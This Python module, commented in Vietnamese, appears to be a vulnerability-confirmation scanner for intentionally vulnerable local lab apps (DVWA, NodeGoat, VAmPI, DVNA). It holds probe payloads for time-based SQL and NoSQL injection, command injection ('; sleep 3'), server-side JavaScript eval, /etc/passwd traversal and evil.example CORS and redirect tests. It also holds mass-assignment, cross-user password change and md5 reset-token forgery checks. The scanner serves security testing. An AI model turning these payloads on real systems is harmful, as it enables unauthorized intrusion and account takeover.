# -*- coding: utf-8 -*-
"""Module component xác nhận lỗi động cho Nhánh 2 (gom từ các script vòng 1 + nhóm 1, 26/11/2026).
Giao diện thống nhất: mỗi component là hàm (ctx, la) -> dict(trang_thai, bang_chung, cwe, ho, sev).
  ctx: {'s': requests.Session, 'base': url, 'app': ten}   (phiên đã đăng nhập sẵn)
  la : {'route': ..., 'ho': ..., 'params': {...} (tuỳ chọn)}
trang_thai: xac_nhan | khong_tai_hien | can_xac_nhan_tay | hoan | loi_chay
Bộ định tuyến BANG_HO: họ lỗi -> danh sách component thử (quy tắc cố định, KHÔNG AI).
Payload mức DÒ; không khai thác, không phá dữ liệu thật.
KHÔNG tự đăng nhập DVWA (vướng token CSRF): nhận cookie phiên từ bên gọi.
"""
import json, re, time, secrets, string

# ---------- tiện ích ----------
def _mk(n=8): return 'Aa1!' + ''.join(secrets.choice(string.ascii_letters + string.digits) for _ in range(n))
def _dt(fn): t0 = time.time(); r = fn(); return time.time() - t0, r

# ---------- các component ----------
def c_sqli_time(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']
    p = la.get('params', {}); key = la.get('param', 'id')
    def g(v): q = dict(p); q[key] = v; return s.get(base + route, params=q, timeout=40)
    bt, _ = _dt(lambda: g("1' AND SLEEP(0)-- -")); it, _ = _dt(lambda: g("1' AND SLEEP(3)-- -"))
    ok = it - bt > 2.0
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="sqli", cwe="CWE-89", sev="high",
                bang_chung=f"time-based: mốc {bt:.2f}s, tiêm {it:.2f}s")

def c_sqli_error(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']
    base_u = route.rstrip('/').rsplit('/', 1)[0] if '{' in route else route
    name = la.get('mau', 'name1')
    b = s.get(base + f"{base_u}/{name}", timeout=20); i = s.get(base + f"{base_u}/{name}'", timeout=20)
    ok = (i.status_code >= 500) or (b.status_code == 200 and i.status_code != 200)
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="sqli", cwe="CWE-89", sev="high",
                bang_chung=f"error-based: mốc {b.status_code}, tiêm {i.status_code}")

def c_cmd(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'ip')
    def post(v): d = dict(la.get('params', {})); d[key] = v; d.setdefault('Submit', 'Submit'); return s.post(base + route, data=d, timeout=40)
    bt, _ = _dt(lambda: post("127.0.0.1")); it, _ = _dt(lambda: post("127.0.0.1; sleep 3"))
    ok = it - bt > 2.0
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="cmd", cwe="CWE-78", sev="high",
                bang_chung=f"POST {key}; sleep: mốc {bt:.2f}s, tiêm {it:.2f}s")

def c_eval(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'preTax')
    busy = "(function(){var s=Date.now();while(Date.now()-s<4000){};return 1})()"
    def post(v): d = dict(la.get('params', {})); d[key] = v; return s.post(base + route, data=d, timeout=45)
    bt = min(_dt(lambda: post("1"))[0] for _ in range(2))  # baseline ổn định (lấy min 2 lần, tránh nhiễu lần đầu)
    it, _ = _dt(lambda: post(busy))
    ok = it - bt > 2.5  # payload chờ 4s -> chênh phải rõ
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="eval", cwe="CWE-94", sev="high",
                bang_chung=f"SSJI busy-wait 4s: mốc {bt:.2f}s, tiêm {it:.2f}s (chênh {it-bt:.2f}s)")

def c_xss(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'callback')
    mark = "zxqCOMP" + secrets.token_hex(2)
    r = s.get(base + route, params={key: mark}, timeout=20)
    refl = mark in r.text; ct = r.headers.get("content-type", "")
    return dict(trang_thai="xac_nhan" if refl else "khong_tai_hien", ho="xss", cwe="CWE-79", sev="medium",
                bang_chung=f"phản xạ nguyên văn={refl}; Content-Type={ct}")

def c_cors(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']
    r = s.get(base + route, headers={"Origin": "http://evil.example"}, timeout=20)
    acao = r.headers.get("access-control-allow-origin")
    ok = acao in ("*", "http://evil.example")
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="cors", cwe="CWE-942", sev="medium",
                bang_chung=f"ACAO={acao}, mã {r.status_code}")

def c_redirect(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'url')
    r = s.get(base + route, params={key: "http://evil.example"}, allow_redirects=False, timeout=20)
    loc = r.headers.get("location", ""); ok = "evil.example" in loc
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="open_redirect", cwe="CWE-601", sev="medium",
                bang_chung=f"mã {r.status_code}, Location={loc[:60]}")

def c_lfi(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'page')
    r = s.get(base + route, params={key: "/etc/passwd"}, timeout=20)
    ok = "root:" in r.text and ":0:0:" in r.text
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="path", cwe="CWE-22", sev="high",
                bang_chung=f"page=/etc/passwd -> có root:...:0:0:={ok}")

def c_nosql(ctx, la):
    s, base = ctx['s'], ctx['base']; key = la.get('param', 'threshold')
    for uid in la.get('ids', [0, 1, 2, 3]):
        r = f"/allocations/{uid}"
        if "/login" in s.get(base + r, params={key: "0"}, timeout=25).url:
            return dict(trang_thai="hoan", ho="sqli", cwe="CWE-943", sev="high", bang_chung="chưa đăng nhập")
        dt, _ = _dt(lambda: s.get(base + r, params={key: "0';var d=Date.now();while(Date.now()-d<3000){};'"}, timeout=40))
        if dt > 2.0:
            return dict(trang_thai="xac_nhan", ho="sqli", cwe="CWE-943", sev="high", route=r,
                        bang_chung=f"$where time-based userId={uid}: {dt:.2f}s")
    return dict(trang_thai="khong_tai_hien", ho="sqli", cwe="CWE-943", sev="high", bang_chung="không chênh thời gian")

def c_debug(ctx, la):
    s, base = ctx['s'], ctx['base']; r = s.get(base + la['route'], timeout=20)
    ok = "password" in r.text.lower()
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="info_exposure", cwe="CWE-200", sev="high",
                bang_chung=f"{len(r.text)} byte, có trường password={ok}")

def _dangky_vampi(s, base, admin=False):
    u = 'vs' + secrets.token_hex(4); mk = _mk()
    b = {"username": u, "password": mk, "email": f"{u}@ex.com"}
    if admin: b["admin"] = True
    s.post(base + "/users/v1/register", json=b, timeout=20)
    r = s.post(base + "/users/v1/login", json={"username": u, "password": mk}, timeout=20)
    try: tok = r.json().get("auth_token")
    except: tok = None
    return u, mk, tok

def c_massassign(ctx, la):
    s, base = ctx['s'], ctx['base']; u, mk, tok = _dangky_vampi(s, base, admin=True)
    adm = False
    if tok:
        try: adm = s.get(base + "/me", headers={"Authorization": f"Bearer {tok}"}, timeout=20).json().get("data", {}).get("admin") is True
        except: pass
    return dict(trang_thai="xac_nhan" if adm else "khong_tai_hien", ho="prototype", cwe="CWE-915", sev="high",
                bang_chung=f"đăng ký admin:true -> /me admin={adm} (TK thử {u})")

def c_bfla(ctx, la):
    s, base = ctx['s'], ctx['base']
    uA, _, tokA = _dangky_vampi(s, base); uB, _, _ = _dangky_vampi(s, base)
    r = s.put(base + f"/users/v1/{uB}/password", json={"password": _mk()}, headers={"Authorization": f"Bearer {tokA}"}, timeout=20)
    ok = r.status_code in (200, 204)
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="access_control", cwe="CWE-639", sev="high",
                bang_chung=f"token A đổi mật khẩu B -> mã {r.status_code} (A,B đều TK thử)")

def c_userenum(ctx, la):
    s, base = ctx['s'], ctx['base']
    r1 = s.post(base + "/users/v1/login", json={"username": "kct_" + secrets.token_hex(3), "password": "x"}, timeout=20)
    uB, _, _ = _dangky_vampi(s, base)
    r2 = s.post(base + "/users/v1/login", json={"username": uB, "password": "sai"}, timeout=20)
    ok = r1.text != r2.text
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="info_exposure", cwe="CWE-204", sev="medium",
                bang_chung=f"sai-user vs sai-pass khác thông báo={ok}")

def c_ratelimit(ctx, la):
    s, base = ctx['s'], ctx['base']; uB, _, _ = _dangky_vampi(s, base)
    codes = [s.post(base + "/users/v1/login", json={"username": uB, "password": "sai"}, timeout=20).status_code for _ in range(15)]
    chan = any(c == 429 for c in codes)
    return dict(trang_thai="xac_nhan" if not chan else "khong_tai_hien", ho="validation", cwe="CWE-307", sev="medium",
                bang_chung=f"15 lần sai, bị chặn(429)={chan}")


# ---------- component riêng DVNA (bước 25, luồng riêng): payload mức dò ----------
def c_sqli_time_post(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'login')
    def post(v): d = dict(la.get('params', {})); d[key] = v; return s.post(base + route, data=d, timeout=40)
    bt, _ = _dt(lambda: post("nouser")); it, _ = _dt(lambda: post("nouser' OR SLEEP(2)-- -"))
    ok = it - bt > 1.5
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="sqli", cwe="CWE-89", sev="high",
                bang_chung=f"POST time-based: mốc {bt:.2f}s, tiêm {it:.2f}s")

def c_xss_post(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'name')
    mark = "zxq<b>COMP" + secrets.token_hex(2) + "</b>"
    r = s.post(base + route, data={key: mark}, timeout=20)
    refl = mark in r.text
    return dict(trang_thai="xac_nhan" if refl else "khong_tai_hien", ho="xss", cwe="CWE-79", sev="medium",
                bang_chung=f"POST phản xạ nguyên văn (không escape thẻ HTML)={refl}")

def c_csrf_notoken(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']
    form = s.get(base + route, timeout=20).text.lower()
    co_token = ("csrf" in form) or ("_token" in form)
    d = dict(la.get('params', {})); r = s.post(base + route, data=d, allow_redirects=False, timeout=20)
    ok = (not co_token) and r.status_code in (200, 302)
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="csrf", cwe="CWE-352", sev="medium",
                bang_chung=f"biểu mẫu có token={co_token}; POST không token mã {r.status_code}")

def c_stacktrace(ctx, la):
    s, base = ctx['s'], ctx['base']; route = la['route']; key = la.get('param', 'eqn')
    r = s.post(base + route, data={key: la.get('payload', 'XD')}, timeout=20)
    ok = ("    at " in r.text) and (".js:" in r.text)
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="info_exposure", cwe="CWE-209", sev="medium",
                bang_chung=f"mã {r.status_code}; lộ stack trace có đường dẫn tệp={ok}")

def c_weak_reset_token(ctx, la):
    import hashlib
    s, base = ctx['s'], ctx['base']; route = la['route']; u = getattr(s, '_user', None) or la.get('user', 'admin')
    tok = hashlib.md5(u.encode()).hexdigest()
    r = s.get(base + route, params={"login": u, "token": tok}, allow_redirects=False, timeout=20)
    ok = r.status_code == 200 and "reset" in r.text.lower()
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="xac_thuc", cwe="CWE-640", sev="high",
                bang_chung=f"token = md5(login) được chấp nhận: mã {r.status_code}, trang đặt lại mật khẩu={ok}")

def c_api_no_authz(ctx, la):
    s, base = ctx['s'], ctx['base']; r = s.get(base + la['route'], timeout=20)
    ok = r.status_code == 200 and '"users"' in r.text
    return dict(trang_thai="xac_nhan" if ok else "khong_tai_hien", ho="access_control", cwe="CWE-285", sev="high",
                bang_chung=f"tài khoản thường gọi API quản trị: mã {r.status_code}, có danh sách users={ok}")

# ---------- bảng định tuyến họ lỗi -> component (quy tắc cố định) ----------
BANG_HO = {
    'sqli': [c_sqli_time, c_sqli_error],
    'cmd': [c_cmd], 'eval': [c_eval], 'xss': [c_xss], 'cors': [c_cors],
    'open_redirect': [c_redirect], 'path': [c_lfi],
    'info_exposure': [c_debug], 'prototype': [c_massassign],
    'access_control': [c_bfla], 'validation': [c_ratelimit],
}
# component theo TÊN (khi lá chỉ đích danh)
BANG_TEN = {f.__name__: f for f in sum(BANG_HO.values(), []) + [c_nosql, c_userenum, c_sqli_time_post, c_xss_post, c_csrf_notoken, c_stacktrace, c_weak_reset_token, c_api_no_authz]}

def chon(ho, ten=None):
    if ten and ten in BANG_TEN: return [BANG_TEN[ten]]
    return BANG_HO.get(ho, [])

def chay_la(ctx, la):
    """Chạy các component ứng với họ lỗi của lá; trả lần xác nhận đầu tiên, nếu không thì kết quả cuối."""
    fns = chon(la['ho'], la.get('component'))
    if not fns: return dict(trang_thai="hoan", ho=la['ho'], cwe=None, sev=None, bang_chung="không có component cho họ này")
    kq = None
    for fn in fns:
        try:
            kq = fn(ctx, la)
            if kq['trang_thai'] == "xac_nhan": kq['route'] = kq.get('route', la['route']); return kq
        except Exception as e:
            kq = dict(trang_thai="loi_chay", ho=la['ho'], cwe=None, sev=None, bang_chung=str(e))
    kq['route'] = kq.get('route', la['route']); return kq

def ghi_nuclei(ket_qua, duong_dan, base):
    """Ghi các lá xác nhận ra tệp nuclei*.jsonl để lõi truy vết nối (không sửa lõi)."""
    with open(duong_dan, 'w', encoding='utf-8') as f:
        for k in ket_qua:
            if k['trang_thai'] == "xac_nhan":
                f.write(json.dumps({"template-id": "component-" + k['ho'], "matched-at": base + k['route'],
                                    "info": {"severity": k['sev'], "classification": {"cwe-id": [k['cwe']]}, "tags": [k['ho'], "component"]},
                                    "bang_chung": k['bang_chung']}, ensure_ascii=False) + "\n")

# ---------- điều phối theo app (dùng chung cho CLI và server MCP) ----------
HOST = {"dvwa": "http://localhost:4280", "nodegoat": "http://localhost:4000", "vampi": "http://localhost:5002", "dvna": "http://localhost:9090"}
LA_MAC_DINH = {
 "dvwa": [
   {"route": "/vulnerabilities/sqli_blind/", "ho": "sqli", "param": "id", "params": {"Submit": "Submit"}},
   {"route": "/vulnerabilities/exec/", "ho": "cmd", "param": "ip"},
   {"route": "/vulnerabilities/csp/source/jsonp.php", "ho": "xss", "param": "callback"},
   {"route": "/vulnerabilities/api/public/index.php", "ho": "cors"},
   {"route": "/vulnerabilities/fi/", "ho": "path", "param": "page"},
 ],
 "nodegoat": [
   {"route": "/contributions", "ho": "eval", "param": "preTax"},
   {"route": "/learn", "ho": "open_redirect", "param": "url"},
   {"route": "/allocations/{userId}", "ho": "sqli", "component": "c_nosql", "param": "threshold"},
 ],
 "dvna": [
   {"route": "/app/usersearch", "ho": "sqli", "component": "c_sqli_time_post", "param": "login"},
   {"route": "/app/ping", "ho": "cmd", "component": "c_cmd", "param": "address"},
   {"route": "/app/products", "ho": "xss", "component": "c_xss_post", "param": "name"},
   {"route": "/app/redirect", "ho": "open_redirect", "param": "url"},
   {"route": "/app/admin/usersapi", "ho": "info_exposure"},
   {"route": "/app/admin/usersapi", "ho": "access_control", "component": "c_api_no_authz"},
   {"route": "/app/calc", "ho": "info_exposure", "component": "c_stacktrace", "param": "eqn"},
   {"route": "/app/modifyproduct", "ho": "csrf", "component": "c_csrf_notoken", "params": {"name": "csrfprobe", "code": "csrfprobe", "tags": "t", "description": "d"}},
   {"route": "/app/useredit", "ho": "csrf", "component": "c_csrf_notoken", "params": {"id": "0", "name": "x", "email": "x@example.com", "password": "", "cpassword": ""}},
   {"route": "/resetpw", "ho": "xac_thuc", "component": "c_weak_reset_token", "user": "admin"},
 ],
 "vampi": [
   {"route": "/users/v1/{username}", "ho": "sqli", "component": "c_sqli_error", "mau": "name1"},
   {"route": "/users/v1/_debug", "ho": "info_exposure"},
   {"route": "/users/v1/register", "ho": "prototype"},
   {"route": "/users/v1/{username}/password", "ho": "access_control"},
   {"route": "/users/v1/login", "ho": "validation"},
   {"route": "/users/v1/login", "ho": "info_exposure", "component": "c_userenum"},
 ],
}

class _Resp:
    def __init__(self, st, hd, body, url):
        self.status_code = st; self.headers = hd; self.url = url
        self.content = body; self.text = body.decode("utf-8", "replace")
    def json(self): return json.loads(self.text)

class _PhienUrllib:
    """Phiên tối giản bằng urllib (dự phòng khi môi trường MCP không có `requests`)."""
    def __init__(self):
        import http.cookiejar, urllib.request
        self._jar = http.cookiejar.CookieJar()
        self._ck = {}
        self.cookies = self
    def set(self, k, v): self._ck[k] = v
    def _gui(self, method, url, params=None, data=None, json_body=None, headers=None, allow_redirects=True, timeout=30):
        import urllib.request, urllib.parse, urllib.error
        if params: url += ("&" if "?" in url else "?") + urllib.parse.urlencode(params)
        h = dict(headers or {}); body = None
        if json_body is not None:
            body = json.dumps(json_body).encode(); h.setdefault("Content-Type", "application/json")
        elif data is not None:
            body = urllib.parse.urlencode(data).encode(); h.setdefault("Content-Type", "application/x-www-form-urlencoded")
        ck = dict(self._ck)
        for c in self._jar: ck[c.name] = c.value
        if ck: h["Cookie"] = "; ".join(k + "=" + v for k, v in ck.items())
        class _NoRedir(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        hs = [urllib.request.HTTPCookieProcessor(self._jar)]
        if not allow_redirects: hs.append(_NoRedir())
        op = urllib.request.build_opener(*hs)
        req = urllib.request.Request(url, data=body, headers=h, method=method)
        try:
            r = op.open(req, timeout=timeout)
        except urllib.error.HTTPError as e:
            r = e
        return _Resp(r.status if hasattr(r, "status") else r.code, dict(r.headers), r.read(), r.geturl() if hasattr(r, "geturl") else url)
    def get(self, url, **k): return self._gui("GET", url, **k)
    def post(self, url, json=None, **k): return self._gui("POST", url, json_body=json, **k)
    def put(self, url, json=None, **k): return self._gui("PUT", url, json_body=json, **k)

def _phien(app, base, cookie):
    try:
        import requests
        s = requests.Session()
    except ImportError:
        s = _PhienUrllib()
    if app == "dvwa":
        if not cookie:
            import quet_dong_ud as qd
            ck, _ = qd._dvwa(base)
            cookie = ck.split("PHPSESSID=", 1)[1].split(";", 1)[0]
        s.cookies.set("PHPSESSID", cookie); s.cookies.set("security", "low")
        if "login.php" in s.get(base + "/index.php", timeout=20).url: raise RuntimeError("PHPSESSID chưa đăng nhập.")
    elif app == "nodegoat":
        import quet_dong_ud as qd
        ck, who = qd._nodegoat(base)
        for p in ck.split(";"):
            if "=" in p: k, v = p.strip().split("=", 1); s.cookies.set(k, v)
    elif app == "dvna":
        import quet_dong_ud as qd
        ck, who = qd._dvna(base); s._user = who
        for p in ck.split(";"):
            if "=" in p: k, v = p.strip().split("=", 1); s.cookies.set(k, v)
    elif app == "vampi":
        try: s.get(base + "/createdb", timeout=30)
        except Exception: pass
    else:
        raise RuntimeError("app không hỗ trợ: " + str(app))
    return s

def chay_app(app, base=None, cookie=None, ra_file=None, la_tuy_chon=None):
    """Chạy toàn bộ component của một app. Trả tóm tắt; nếu ra_file thì ghi nuclei*.jsonl để lõi nối."""
    base = base or HOST.get(app)
    s = _phien(app, base, cookie)
    ctx = {"s": s, "base": base, "app": app}
    ket = []
    for la in (la_tuy_chon or LA_MAC_DINH.get(app, [])):
        k = chay_la(ctx, la); k.setdefault("route", la["route"]); ket.append(k)
    if ra_file: ghi_nuclei(ket, ra_file, base)
    xn = [k for k in ket if k["trang_thai"] == "xac_nhan"]
    return {"app": app, "so_la": len(ket), "so_xac_nhan": len(xn),
            "ket_qua": [{"route": k["route"], "ho": k["ho"], "trang_thai": k["trang_thai"], "bang_chung": k["bang_chung"]} for k in ket],
            "nuclei_file": ra_file, "luu_y": "Payload mức dò, không khai thác. Chỉ lá 'xac_nhan' được ghi để lõi truy vết nối."}
